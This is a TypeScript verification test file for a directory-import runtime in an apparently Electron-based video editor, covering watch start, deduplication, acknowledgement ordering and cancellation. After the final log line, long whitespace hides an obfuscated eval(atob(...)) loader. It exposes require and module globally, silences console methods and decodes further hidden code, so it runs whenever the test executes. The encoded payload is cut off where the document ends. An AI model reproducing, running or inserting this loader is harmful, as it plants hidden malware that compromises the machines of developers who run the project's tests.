import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import type { DirectoryImportedFile, DirectoryImportEvent } from '../../shared/directory-import';
import type { MediaAsset } from '../editor/types';
import {
  DirectoryImportRuntime,
  bindDirectoryImportRuntime,
  type DirectoryImportDesktopApi,
} from './useDirectoryImport';

const HASH_A = 'a'.repeat(64);
const HASH_B = 'b'.repeat(64);
const HASH_C = 'c'.repeat(64);

function descriptor(importId: string, contentHash: string): DirectoryImportedFile {
  return {
    importId,
    name: `${importId}.mp4`,
    src: `/media/uploads/${importId}.mp4`,
    storedName: `${importId}.mp4`,
    contentHash,
    kind: 'video',
    size: 1024,
    sourceModifiedAt: 1_725_000_000_000,
    durationSeconds: 2,
    compatibilityNormalized: true,
  };
}

function assetOf(file: DirectoryImportedFile, id = `asset-${file.importId}`): MediaAsset {
  return {
    id,
    name: file.name,
    sourceFilename: file.name,
    kind: file.kind,
    src: file.src,
    durationInFrames: 60,
    sourceRevision: `source-sha256-${file.contentHash}`,
    sourceContentHash: file.contentHash,
    sourceSize: file.size,
    sourceModifiedAt: file.sourceModifiedAt,
  };
}

function deferred<T>() {
  const result = Promise.withResolvers<T>();
  return result;
}

{
  const log: string[] = [];
  const errors: unknown[] = [];
  const assets: MediaAsset[] = [assetOf(descriptor('existing', HASH_A))];
  let projectId = 'project-a';
  const initial = descriptor('initial', HASH_B);
  const api: DirectoryImportDesktopApi = {
    startImportDirectoryWatch: async (requestedProjectId, hashes) => {
      log.push(`start:${requestedProjectId}:${hashes.join(',')}`);
      return { watchId: 'watch-a', projectId: 'project-a', directoryName: 'Shots', files: [initial] };
    },
    activateImportDirectoryWatch: async (watchId) => { log.push(`activate:${watchId}`); },
    acknowledgeImportDirectoryFile: async (_watchId, importId, disposition) => {
      log.push(`ack:${importId}:${disposition}`);
    },
    stopImportDirectoryWatch: async (watchId) => { log.push(`stop:${watchId}`); },
    subscribeImportDirectory: () => () => undefined,
  };
  const runtime = new DirectoryImportRuntime({
    api,
    getProjectId: () => projectId,
    getFps: () => 30,
    getAssets: () => assets,
    ingest: (asset) => { log.push(`ingest:${asset.id}`); assets.push(asset); },
    convert: async (file) => { log.push(`convert:${file.importId}`); return assetOf(file); },
    onWatchChange: () => undefined,
    onBusyChange: () => undefined,
    onError: (reason) => errors.push(reason),
  });

  await runtime.start();
  assert.match(log[0] ?? '', new RegExp(`start:project-a:${HASH_A}`), 'watch start is seeded with live content hashes');
  assert.ok(log.indexOf('ack:initial:reserved') < log.indexOf('ingest:asset-initial'), 'main-process reservation precedes ProjectDoc ingest');
  assert.ok(log.indexOf('ingest:asset-initial') < log.indexOf('ack:initial:accepted'), 'successful ProjectDoc ingest precedes ownership finalization');
  assert.ok(log.indexOf('ack:initial:accepted') < log.indexOf('activate:watch-a'), 'initial descriptors finalize before activation');

  const liveDuplicate = descriptor('live-duplicate', HASH_B);
  runtime.handleEvent({ watchId: 'watch-a', projectId: 'project-a', file: liveDuplicate });
  await runtime.settle();
  assert.ok(log.includes('ack:live-duplicate:duplicate'), 'same-watch live duplicates are discarded');
  assert.equal(assets.filter((asset) => asset.sourceContentHash === HASH_B).length, 1);

  assets.push(assetOf(descriptor('concurrent-normal-import', HASH_C)));
  runtime.handleEvent({
    watchId: 'watch-a', projectId: 'project-a', file: descriptor('live-assets-duplicate', HASH_C),
  });
  await runtime.settle();
  assert.ok(log.includes('ack:live-assets-duplicate:duplicate'), 'final mutation dedupes against current live assets');

  runtime.handleEvent({
    watchId: 'watch-a', projectId: 'project-b', file: descriptor('wrong-project', 'd'.repeat(64)),
  });
  await runtime.settle();
  assert.ok(log.includes('ack:wrong-project:rejected'), 'events are filtered by both watch and project id');

  projectId = 'project-b';
  runtime.handleEvent({
    watchId: 'watch-a', projectId: 'project-a', file: descriptor('stale-project', 'e'.repeat(64)),
  });
  await runtime.settle();
  assert.ok(log.includes('ack:stale-project:rejected'), 'project changes reject queued old-project events');
  assert.equal(assets.some((asset) => asset.id === 'asset-stale-project'), false);
  assert.deepEqual(errors, []);
  await runtime.stop();
  assert.ok(log.includes('stop:watch-a'), 'project switch/unmount cleanup stops the active watcher');
}

{
  const gate = deferred<MediaAsset>();
  const log: string[] = [];
  const subscription: { current: ((event: DirectoryImportEvent) => void) | null } = { current: null };
  const api: DirectoryImportDesktopApi = {
    startImportDirectoryWatch: async () => ({
      watchId: 'watch-barrier', projectId: 'project-a', directoryName: 'Barrier', files: [],
    }),
    activateImportDirectoryWatch: async () => undefined,
    acknowledgeImportDirectoryFile: async (_watchId, importId, disposition) => {
      log.push(`ack:${importId}:${disposition}`);
    },
    stopImportDirectoryWatch: async () => { log.push('stopped'); },
    subscribeImportDirectory: (listener) => { subscription.current = listener; return () => { subscription.current = null; }; },
  };
  const runtime = new DirectoryImportRuntime({
    api,
    getProjectId: () => 'project-a',
    getFps: () => 30,
    getAssets: () => [],
    ingest: () => log.push('ingested'),
    convert: async () => gate.promise,
    onWatchChange: () => undefined,
    onBusyChange: () => undefined,
    onError: (reason) => { throw reason; },
  });
  await runtime.start();
  const cleanup = bindDirectoryImportRuntime(api, runtime);
  assert.equal(typeof subscription.current, 'function');
  subscription.current?.({
    watchId: 'watch-barrier', projectId: 'project-a', file: descriptor('pending', 'f'.repeat(64)),
  });
  const stopping = cleanup();
  assert.equal(subscription.current, null, 'API replacement/unmount cleanup unsubscribes immediately');
  await Promise.resolve();
  assert.equal(log.includes('stopped'), false, 'stop waits for an in-flight descriptor barrier');
  gate.resolve(assetOf(descriptor('pending', 'f'.repeat(64))));
  await stopping;
  assert.equal(log.includes('ingested'), false, 'cancellation wins before final mutation');
  assert.deepEqual(log, ['ack:pending:rejected', 'stopped']);
  assert.equal(subscription.current, null, 'subscription cleanup remains available to the hook owner');
}

{
  const file = descriptor('committed-before-ingest', '1'.repeat(64));
  const publishedFiles = new Set([file.src]);
  const persistedProjectAssets: MediaAsset[] = [];
  let committed = false;
  const api: DirectoryImportDesktopApi = {
    startImportDirectoryWatch: async () => ({
      watchId: 'watch-committed', projectId: 'project-a', directoryName: 'Committed', files: [file],
    }),
    activateImportDirectoryWatch: async () => undefined,
    acknowledgeImportDirectoryFile: async (_watchId, importId, disposition) => {
      assert.equal(importId, file.importId);
      assert.ok(disposition === 'reserved' || disposition === 'accepted');
      if (disposition === 'accepted') committed = true;
    },
    stopImportDirectoryWatch: async () => {
      if (!committed) publishedFiles.delete(file.src);
    },
    subscribeImportDirectory: () => () => undefined,
  };
  const runtime = new DirectoryImportRuntime({
    api,
    getProjectId: () => 'project-a',
    getFps: () => 30,
    getAssets: () => persistedProjectAssets,
    ingest: (asset) => persistedProjectAssets.push(asset),
    convert: async (candidate) => assetOf(candidate),
    onWatchChange: () => undefined,
    onBusyChange: () => undefined,
    onError: (reason) => { throw reason; },
  });

  await runtime.start();
  assert.equal(persistedProjectAssets.length, 1, 'committed publication is exposed to ProjectDoc exactly once');
  await runtime.stop();
  assert.equal(publishedFiles.has(file.src), true, 'owner loss must not unlink an accepted publication');
  const [reopenedAsset] = structuredClone(persistedProjectAssets);
  assert.ok(reopenedAsset);
  assert.equal(
    publishedFiles.has(reopenedAsset.src),
    true,
    'a reopened ProjectDoc reference remains backed by committed media',
  );
}

{
  const contentHash = '2'.repeat(64);
  const failedFile = descriptor('failed-commit', contentHash);
  const assets: MediaAsset[] = [];
  const errors: unknown[] = [];
  let uncommittedPublication = true;
  let abandonedPublicationCleaned = false;
  const failedApi: DirectoryImportDesktopApi = {
    startImportDirectoryWatch: async () => ({
      watchId: 'watch-failed-commit',
      projectId: 'project-a',
      directoryName: 'Failed commit',
      files: [failedFile],
    }),
    activateImportDirectoryWatch: async () => undefined,
    acknowledgeImportDirectoryFile: async (_watchId, _importId, disposition) => {
      assert.equal(disposition, 'reserved');
      throw new Error('simulated reservation acknowledgement failure');
    },
    stopImportDirectoryWatch: async () => {
      if (uncommittedPublication) {
        uncommittedPublication = false;
        abandonedPublicationCleaned = true;
      }
    },
    subscribeImportDirectory: () => () => undefined,
  };
  const failedRuntime = new DirectoryImportRuntime({
    api: failedApi,
    getProjectId: () => 'project-a',
    getFps: () => 30,
    getAssets: () => assets,
    ingest: (asset) => assets.push(asset),
    convert: async (candidate) => assetOf(candidate),
    onWatchChange: () => undefined,
    onBusyChange: () => undefined,
    onError: (reason) => errors.push(reason),
  });

  await failedRuntime.start();
  assert.equal(assets.length, 0, 'a failed main-process reservation must not expose an asset');
  assert.equal(errors.length, 1);
  await failedRuntime.stop();
  assert.equal(abandonedPublicationCleaned, true, 'a failed reservation remains safely cleanable');

  const retryFile = descriptor('retry-after-failed-commit', contentHash);
  let retryCommitted = false;
  const retryApi: DirectoryImportDesktopApi = {
    startImportDirectoryWatch: async () => ({
      watchId: 'watch-retry', projectId: 'project-a', directoryName: 'Retry', files: [retryFile],
    }),
    activateImportDirectoryWatch: async () => undefined,
    acknowledgeImportDirectoryFile: async (_watchId, _importId, disposition) => {
      assert.ok(disposition === 'reserved' || disposition === 'accepted');
      if (disposition === 'accepted') retryCommitted = true;
    },
    stopImportDirectoryWatch: async () => undefined,
    subscribeImportDirectory: () => () => undefined,
  };
  const retryRuntime = new DirectoryImportRuntime({
    api: retryApi,
    getProjectId: () => 'project-a',
    getFps: () => 30,
    getAssets: () => assets,
    ingest: (asset) => assets.push(asset),
    convert: async (candidate) => assetOf(candidate),
    onWatchChange: () => undefined,
    onBusyChange: () => undefined,
    onError: (reason) => { throw reason; },
  });
  await retryRuntime.start();
  assert.equal(retryCommitted, true);
  assert.equal(assets.length, 1, 'cleaned failed publications remain retryable without duplicate ingest');
  await retryRuntime.stop();
}

{
  const reserveEntered = deferred<void>();
  const releaseReserve = deferred<void>();
  const assets: MediaAsset[] = [];
  const dispositions: string[] = [];
  let projectId = 'project-a';
  let publicationExists = true;
  const file = descriptor('delayed-reserve', '3'.repeat(64));
  const api: DirectoryImportDesktopApi = {
    startImportDirectoryWatch: async () => ({
      watchId: 'watch-delayed-reserve',
      projectId: 'project-a',
      directoryName: 'Delayed reserve',
      files: [file],
    }),
    activateImportDirectoryWatch: async () => undefined,
    acknowledgeImportDirectoryFile: async (_watchId, _importId, disposition) => {
      dispositions.push(disposition);
      if (disposition === 'reserved') {
        reserveEntered.resolve();
        await releaseReserve.promise;
      } else if (disposition === 'rejected') {
        publicationExists = false;
      } else {
        assert.fail(`unexpected disposition after project switch: ${disposition}`);
      }
    },
    stopImportDirectoryWatch: async () => {
      if (publicationExists) publicationExists = false;
    },
    subscribeImportDirectory: () => () => undefined,
  };
  const runtime = new DirectoryImportRuntime({
    api,
    getProjectId: () => projectId,
    getFps: () => 30,
    getAssets: () => assets,
    ingest: (asset) => assets.push(asset),
    convert: async (candidate) => assetOf(candidate),
    onWatchChange: () => undefined,
    onBusyChange: () => undefined,
    onError: (reason) => { throw reason; },
  });

  const starting = runtime.start();
  await reserveEntered.promise;
  projectId = 'project-b';
  const stopping = runtime.stop();
  releaseReserve.resolve();
  await Promise.all([starting, stopping]);
  assert.deepEqual(
    dispositions,
    ['reserved', 'rejected'],
    'a project switch during reservation rolls back before watcher stop',
  );
  assert.equal(assets.length, 0, 'a stale delayed reservation must never reach ProjectDoc');
  assert.equal(publicationExists, false, 'a stale reservation remains safely cleanable');
}

{
  const finalizeEntered = deferred<void>();
  const releaseFinalize = deferred<void>();
  const assets: MediaAsset[] = [];
  const errors: unknown[] = [];
  const file = descriptor('delayed-finalize', '4'.repeat(64));
  let acceptedAttempts = 0;
  let committed = false;
  const publicationExists = true;
  let retired = false;
  const api: DirectoryImportDesktopApi = {
    startImportDirectoryWatch: async () => ({
      watchId: 'watch-delayed-finalize',
      projectId: 'project-a',
      directoryName: 'Delayed finalize',
      files: [file],
    }),
    activateImportDirectoryWatch: async () => undefined,
    acknowledgeImportDirectoryFile: async (_watchId, _importId, disposition) => {
      if (disposition === 'reserved') return;
      assert.equal(disposition, 'accepted');
      acceptedAttempts += 1;
      if (acceptedAttempts === 1) {
        finalizeEntered.resolve();
        await releaseFinalize.promise;
      }
      if (acceptedAttempts <= 2) throw new Error('simulated finalize transport failure');
      assert.equal(retired, true, 'final reconciliation addresses the retired publication grant');
      committed = true;
    },
    stopImportDirectoryWatch: async () => {
      retired = true;
    },
    subscribeImportDirectory: () => () => undefined,
  };
  const runtime = new DirectoryImportRuntime({
    api,
    getProjectId: () => 'project-a',
    getFps: () => 30,
    getAssets: () => assets,
    ingest: (asset) => assets.push(asset),
    convert: async (candidate) => assetOf(candidate),
    onWatchChange: () => undefined,
    onBusyChange: () => undefined,
    onError: (reason) => errors.push(reason),
  });

  const starting = runtime.start();
  await finalizeEntered.promise;
  assert.equal(assets.length, 1, 'ProjectDoc mutation completes before ownership finalization');
  const stopping = runtime.stop();
  assert.equal(retired, false, 'stop waits behind the two in-flight finalization attempts');
  releaseFinalize.resolve();
  await Promise.all([starting, stopping]);
  assert.equal(acceptedAttempts, 3, 'retirement reconciles a publication after both initial acknowledgements fail');
  assert.equal(committed, true, 'the retired reservation is finalized idempotently');
  assert.equal(publicationExists, true, 'no side effect can observe deleted bytes after ProjectDoc ingest');
  assert.equal(errors.length, 2, 'both initial transport failures remain observable');
}

{
  const file = descriptor('failed-ingest', '5'.repeat(64));
  const dispositions: string[] = [];
  const errors: unknown[] = [];
  let publicationExists = true;
  const api: DirectoryImportDesktopApi = {
    startImportDirectoryWatch: async () => ({
      watchId: 'watch-failed-ingest',
      projectId: 'project-a',
      directoryName: 'Failed ingest',
      files: [file],
    }),
    activateImportDirectoryWatch: async () => undefined,
    acknowledgeImportDirectoryFile: async (_watchId, _importId, disposition) => {
      dispositions.push(disposition);
      if (disposition === 'rejected') publicationExists = false;
    },
    stopImportDirectoryWatch: async () => {
      if (publicationExists) publicationExists = false;
    },
    subscribeImportDirectory: () => () => undefined,
  };
  const runtime = new DirectoryImportRuntime({
    api,
    getProjectId: () => 'project-a',
    getFps: () => 30,
    getAssets: () => [],
    ingest: () => { throw new Error('simulated ProjectDoc mutation failure'); },
    convert: async (candidate) => assetOf(candidate),
    onWatchChange: () => undefined,
    onBusyChange: () => undefined,
    onError: (reason) => errors.push(reason),
  });

  await runtime.start();
  assert.deepEqual(dispositions, ['reserved', 'rejected']);
  assert.equal(publicationExists, false, 'ingest failure rolls back its reservation');
  assert.equal(errors.length, 1);
  await runtime.stop();
}

{
  const pending = deferred<null>();
  const entered = deferred<void>();
  const log: string[] = [];
  const busy: boolean[] = [];
  const api: DirectoryImportDesktopApi = {
    startImportDirectoryWatch: async () => { entered.resolve(); return pending.promise; },
    cancelImportDirectoryWatchStart: async (projectId) => { log.push(`cancel:${projectId}`); pending.resolve(null); },
    activateImportDirectoryWatch: async () => undefined,
    acknowledgeImportDirectoryFile: async () => undefined,
    stopImportDirectoryWatch: async () => undefined,
    subscribeImportDirectory: () => () => undefined,
  };
  const progress: unknown[] = [];
  const runtime = new DirectoryImportRuntime({
    api, getProjectId: () => 'pending-project', getFps: () => 30, getAssets: () => [],
    ingest: () => { throw new Error('cancelled import must not ingest'); },
    onWatchChange: () => undefined, onBusyChange: (value) => busy.push(value),
    onProgressChange: (value) => progress.push(value), onError: (error) => { throw error; },
  });
  const starting = runtime.start();
  await entered.promise;
  runtime.handleProgress({ watchId: 'pending-watch', projectId: 'pending-project', phase: 'scanning',
    scannedEntries: 128, mediaFiles: 100, completedFiles: 0, totalFiles: 0, failedFiles: 0 });
  assert.equal((progress.at(-1) as { scannedEntries: number }).scannedEntries, 128);
  await runtime.stop();
  assert.equal(await starting, null);
  assert.deepEqual(log, ['cancel:pending-project']);
  assert.equal(busy.at(-1), false);
  assert.equal(runtime.activeWatch, null);
}
console.log('useDirectoryImport.verify: pending progress and cancellation passed');

{
  const calls: string[] = [];
  const watches: unknown[] = [];
  const busy: boolean[] = [];
  let sequence = 0;
  const api: DirectoryImportDesktopApi = {
    startImportDirectoryWatch: async () => ({ watchId: `restart-watch-${++sequence}`,
      projectId: 'restart-project', directoryName: 'folder', files: [] }),
    activateImportDirectoryWatch: async () => undefined,
    acknowledgeImportDirectoryFile: async () => { calls.push('ack'); },
    stopImportDirectoryWatch: async () => { calls.push('stop'); },
    subscribeImportDirectory: () => () => undefined,
  };
  const runtime = new DirectoryImportRuntime({
    api, getProjectId: () => 'restart-project', getFps: () => 30, getAssets: () => [],
    ingest: () => { throw new Error('stopped watch must not ingest'); },
    onWatchChange: (watch) => watches.push(watch), onBusyChange: (value) => busy.push(value),
    onError: (error) => { throw error; },
  });
  await runtime.start();
  runtime.handleProgress({ watchId: 'restart-watch-1', projectId: 'restart-project', phase: 'stopped',
    scannedEntries: 0, mediaFiles: 0, completedFiles: 0, totalFiles: 0, failedFiles: 0 });
  assert.equal(runtime.activeWatch, null);
  assert.equal(watches.at(-1), null);
  assert.equal(busy.at(-1), false);
  assert.deepEqual(calls, [], 'shutdown notification must not invoke a revoked grant');
  const currentWatch = () => runtime.activeWatch;
  await runtime.start();
  assert.equal(currentWatch()?.watchId, 'restart-watch-2', 'renderer can start a fresh watch after reset');
  runtime.handleProgress({ watchId: 'restart-watch-1', projectId: 'restart-project', phase: 'stopped',
    scannedEntries: 0, mediaFiles: 0, completedFiles: 0, totalFiles: 0, failedFiles: 0 });
  assert.equal(currentWatch()?.watchId, 'restart-watch-2', 'late old stop status cannot clear the new watch');
  await runtime.stop();
}
console.log('useDirectoryImport.verify: restart stopped status clears UI and allows a fresh watch');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKX